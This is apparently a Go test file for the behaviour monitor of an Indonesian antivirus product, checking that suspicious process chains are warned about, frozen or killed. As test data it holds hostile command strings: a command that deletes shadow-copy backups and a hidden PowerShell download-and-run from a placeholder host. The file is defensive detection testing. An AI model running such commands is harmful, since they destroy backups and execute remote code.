package main

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"hanyajasa/antivirus/sistem"
)

func tunggu(t *testing.T, apa string, f func() bool) {
	t.Helper()
	for i := 0; i < 300; i++ {
		if f() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatal("tidak terjadi: " + apa)
}

// awasiPalsu menyalakan pengawasan dengan kabar buatan; hasilnya fungsi untuk melahirkan proses.
func awasiPalsu(t *testing.T, l *Layanan, k *komputerPalsu, tanda string) func(pid, induk int, jalur, perintah string) {
	lama := kabarProses
	ctx, batal := context.WithCancel(context.Background())
	usai := make(chan struct{})
	t.Cleanup(func() { batal(); <-usai; kabarProses = lama })
	kirim := make(chan func(sistem.KejadianProses), 1)
	kabarProses.awasi = func(ctx context.Context, siap func(), lapor func(sistem.KejadianProses)) error {
		siap()
		kirim <- lapor
		<-ctx.Done()
		return nil
	}
	kabarProses.baca = func(pid int) (sistem.Proses, bool) { k.mu.Lock(); defer k.mu.Unlock(); p, ok := k.p[pid]; return p, ok }
	kabarProses.tanda = func(string) (string, string) { return tanda, "" }
	go func() { l.jagaProses(ctx); close(usai) }()
	lapor := <-kirim
	return func(pid, induk int, jalur, perintah string) {
		k.mu.Lock()
		k.p[pid] = sistem.Proses{PID: pid, Induk: induk, Jalur: jalur, Mulai: int64(pid) * 1000}
		k.mu.Unlock()
		lapor(sistem.KejadianProses{PID: pid, Induk: induk, Nama: filepath.Base(strings.ReplaceAll(jalur, `\`, "/")), Perintah: perintah, Jenis: sistem.ProsesMulai})
	}
}

const (
	cmdUji = `C:\Windows\System32\cmd.exe`
	psUji  = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	hapus  = `cmd /c vssadmin delete shadows /all /quiet`
)

func TestPerilakuDiperingatkan(t *testing.T) {
	l, k := layananUji(t), pasangPalsu(t)
	lahir := awasiPalsu(t, l, k, sistem.TTTanpa)
	if ok, _ := l.keadaanSeketika(); !ok {
		t.Error("tidak tercatat aktif")
	}
	lahir(60001, 1, `C:\Users\Budi\pemeras.exe`, "pemeras")
	lahir(60002, 60001, cmdUji, hapus)
	tunggu(t, "peringatan", func() bool { return len(l.daftarVirus()) == 1 })
	v := l.daftarVirus()[0]
	if v.Ancaman != "Perilaku.HapusCadangan" || v.Nama != "pemeras.exe" || v.Status != pelakuJalan || len(v.Rantai) != 2 || len(k.jejak) != 0 {
		t.Fatalf("%+v jejak %v", v, k.jejak)
	}
	lahir(60003, 60001, cmdUji, hapus) // kegiatan yang sama menambah catatan yang ada
	tunggu(t, "proses ketiga", func() bool { d := l.daftarVirus(); return len(d) == 1 && len(d[0].Proses) == 3 })

	if _, err := l.tindakVirus(v.ID, "izinkan"); err != nil {
		t.Fatal(err)
	}
	lahir(60004, 60001, cmdUji, hapus)
	lahir(60005, 1, psUji, `powershell -w hidden IEX(iwr http://x/a)`) // penanda bahwa 60004 sudah diolah
	tunggu(t, "PowerShell", func() bool { return len(l.daftarVirus()) == 2 })
	if d := l.daftarVirus(); d[1].Status != pelakuLanjut || len(d[1].Proses) != 3 {
		t.Errorf("yang diizinkan diperingatkan lagi: %+v", d[1])
	}

	// izin untuk PowerShell hanya berlaku bagi baris perintah yang sama
	if _, err := l.tindakVirus(l.daftarVirus()[0].ID, "izinkan"); err != nil {
		t.Fatal(err)
	}
	lahir(60006, 1, psUji, `powershell -w hidden IEX(iwr http://x/a)`)
	lahir(60007, 1, psUji, `powershell -w hidden IEX(iwr http://x/LAIN)`)
	tunggu(t, "perintah lain", func() bool { return len(l.daftarVirus()) == 3 })
	if l.daftarVirus()[0].Proses[0].PID != 60007 {
		t.Errorf("%+v", l.daftarVirus()[0])
	}
	for _, h := range l.kfg.Ambil().HashDiizinkan {
		t.Error("izin perilaku tidak boleh mengizinkan berkasnya:", h)
	}

	l.kfg.Ubah(func(c *Konfigurasi) { c.Perilaku = false })
	lahir(60008, 1, psUji, `powershell -w hidden IEX(iwr http://x/MATI)`)
	time.Sleep(100 * time.Millisecond)
	if len(l.daftarVirus()) != 3 {
		t.Error("tetap dinilai walau dimatikan")
	}
}

func TestPerilakuDibekukan(t *testing.T) {
	l, k := layananUji(t), pasangPalsu(t)
	l.kfg.Ubah(func(c *Konfigurasi) { c.PerilakuBekukan = true })
	lahir := awasiPalsu(t, l, k, sistem.TTTanpa)
	lahir(60001, 1, `C:\Users\Budi\pemeras.exe`, "pemeras")
	lahir(60002, 60001, cmdUji, hapus)
	tunggu(t, "pembekuan", func() bool { return len(l.daftarVirus()) == 1 })
	v := l.daftarVirus()[0]
	if v.Status != pelakuBeku || fmt.Sprint(k.jejak) != "[beku 60001 beku 60002]" {
		t.Fatalf("%+v %v", v, k.jejak)
	}
	if _, err := l.tindakVirus(v.ID, "tutup"); err == nil {
		t.Error("catatan yang masih beku bisa ditutup")
	}
	lahir(60003, 60001, cmdUji, hapus)
	tunggu(t, "anak baru", func() bool { return len(l.daftarVirus()[0].Proses) == 3 })
	if k.beku[60001] != 1 {
		t.Error("pelaku dibekukan dua kali")
	}
	if _, err := l.tindakVirus(v.ID, "matikan"); err != nil {
		t.Fatal(err)
	}
	if v = l.daftarVirus()[0]; v.Status != pelakuMati || v.hitung(pelakuMati) != 3 || v.Karantina != "" {
		t.Errorf("%+v", v)
	}
	// muncul lagi sesudah dimatikan: catatan baru, lalu dilanjutkan pengguna
	lahir(60011, 1, `C:\Users\Budi\pemeras.exe`, "pemeras")
	lahir(60012, 60011, cmdUji, hapus)
	tunggu(t, "catatan baru", func() bool { return len(l.daftarVirus()) == 2 })
	if _, err := l.tindakVirus(l.daftarVirus()[0].ID, "lanjut"); err != nil || k.beku[60011] != 0 || k.beku[60012] != 0 {
		t.Error("tidak dilanjutkan:", err, k.beku)
	}
}

func TestPerilakuBertandaTangan(t *testing.T) {
	l, k := layananUji(t), pasangPalsu(t)
	l.kfg.Ubah(func(c *Konfigurasi) { c.PerilakuBekukan = true })
	lahir := awasiPalsu(t, l, k, sistem.TTSah)
	lahir(60001, 1, `C:\Program Files\Cadangan\cadangan.exe`, "cadangan")
	lahir(60002, 60001, cmdUji, hapus)
	tunggu(t, "peringatan", func() bool { return len(l.daftarVirus()) == 1 })
	if v := l.daftarVirus()[0]; v.Status != pelakuJalan || len(k.jejak) != 0 {
		t.Errorf("program bertanda tangan sah ikut dibekukan: %+v", v)
	}
	delete(k.p, 60001)
	delete(k.p, 60002)
	l.segarkanVirus()
	if v := l.daftarVirus()[0]; v.Status != pelakuBerakhir {
		t.Errorf("status %q", v.Status)
	}
}

func TestProgramSeketika(t *testing.T) {
	l, k := layananUji(t), pasangPalsu(t)
	j, h := virusUji(t, l, "kilat.exe", "100")
	lahir := awasiPalsu(t, l, k, "")
	lahir(60001, 1, j, "kilat")
	tunggu(t, "virus dimatikan", func() bool { d := l.daftarVirus(); return len(d) == 1 && d[0].Status == pelakuMati })
	if v := l.daftarVirus()[0]; v.SHA256 != h.SHA256 || v.Karantina == "" {
		t.Errorf("%+v", v)
	}
	if _, ada := k.p[60001]; ada {
		t.Error("masih berjalan")
	}
}

func TestMilikSendiri(t *testing.T) {
	l := layananUji(t)
	l.exe = `C:\Program Files\HanyaJasa Antivirus\HanyaJasaAV.exe`
	s := func(induk *simpul, jalur string) *simpul {
		return &simpul{Proses: sistem.Proses{PID: 70000, Jalur: jalur}, induk: induk}
	}
	av := s(nil, l.exe)
	if !l.milikSendiri(s(s(av, cmdUji), psUji)) {
		t.Error("alat yang dijalankan aplikasi ini ikut dinilai")
	}
	if l.milikSendiri(s(s(av, `C:\Program Files\Peramban\peramban.exe`), psUji)) {
		t.Error("turunan peramban lolos")
	}
	if l.milikSendiri(s(nil, psUji)) {
		t.Error("proses lain dianggap milik sendiri")
	}
}

func TestSeketikaGagal(t *testing.T) {
	l := layananUji(t)
	lama := kabarProses
	defer func() { kabarProses = lama }()
	kabarProses.awasi = func(context.Context, func(), func(sistem.KejadianProses)) error { return errors.New("butuh admin") }
	if err := l.awasiSekali(context.Background()); err == nil {
		t.Fatal("galat hilang")
	}
	ctx, batal := context.WithCancel(context.Background())
	usai := make(chan struct{})
	go func() { l.jagaProses(ctx); close(usai) }()
	tunggu(t, "galat tercatat", func() bool { ok, g := l.keadaanSeketika(); return !ok && g == "butuh admin" })
	batal()
	<-usai
}

// Pemicunya harus tetap diketahui walau prosesnya sudah berakhir, misalnya setelah dimatikan karena terdeteksi.
func TestRiwayatNyala(t *testing.T) {
	l, k := layananUji(t), pasangPalsu(t)
	lahir := awasiPalsu(t, l, k, sistem.TTTanpa)
	const j = `C:\Users\Budi\AppData\Local\App\bandel.exe`
	lahir(61001, 1, `C:\Windows\System32\svchost.exe`, `svchost.exe -k netsvcs -p -s Schedule`)
	for i := 0; i < maksNyala+2; i++ {
		lahir(61010+i, 61001, j, `"`+j+`" /jadwal`)
	}
	tunggu(t, "semua penyalaan", func() bool { d := l.riwayatNyala(j); return len(d) > 0 && d[0].PID == 61010+maksNyala+1 })
	h := sistem.HasilSumber{Temuan: []sistem.Temuan{{Jenis: sistem.JenisTugas, Nama: `\Bandel`, Perintah: j + " /jadwal", Aktif: true}}}
	h.Lengkapi(l.riwayatNyala("BANDEL.exe"))
	if len(h.Riwayat) != maksNyala || h.Riwayat[0].Pemicu != `Task Scheduler: \Bandel` || !h.Riwayat[0].Yakin {
		t.Errorf("%+v", h.Riwayat)
	}
	if l.riwayatNyala("") != nil || len(l.riwayatNyala("lain.exe")) != 0 {
		t.Error("program lain ikut terbawa")
	}
}
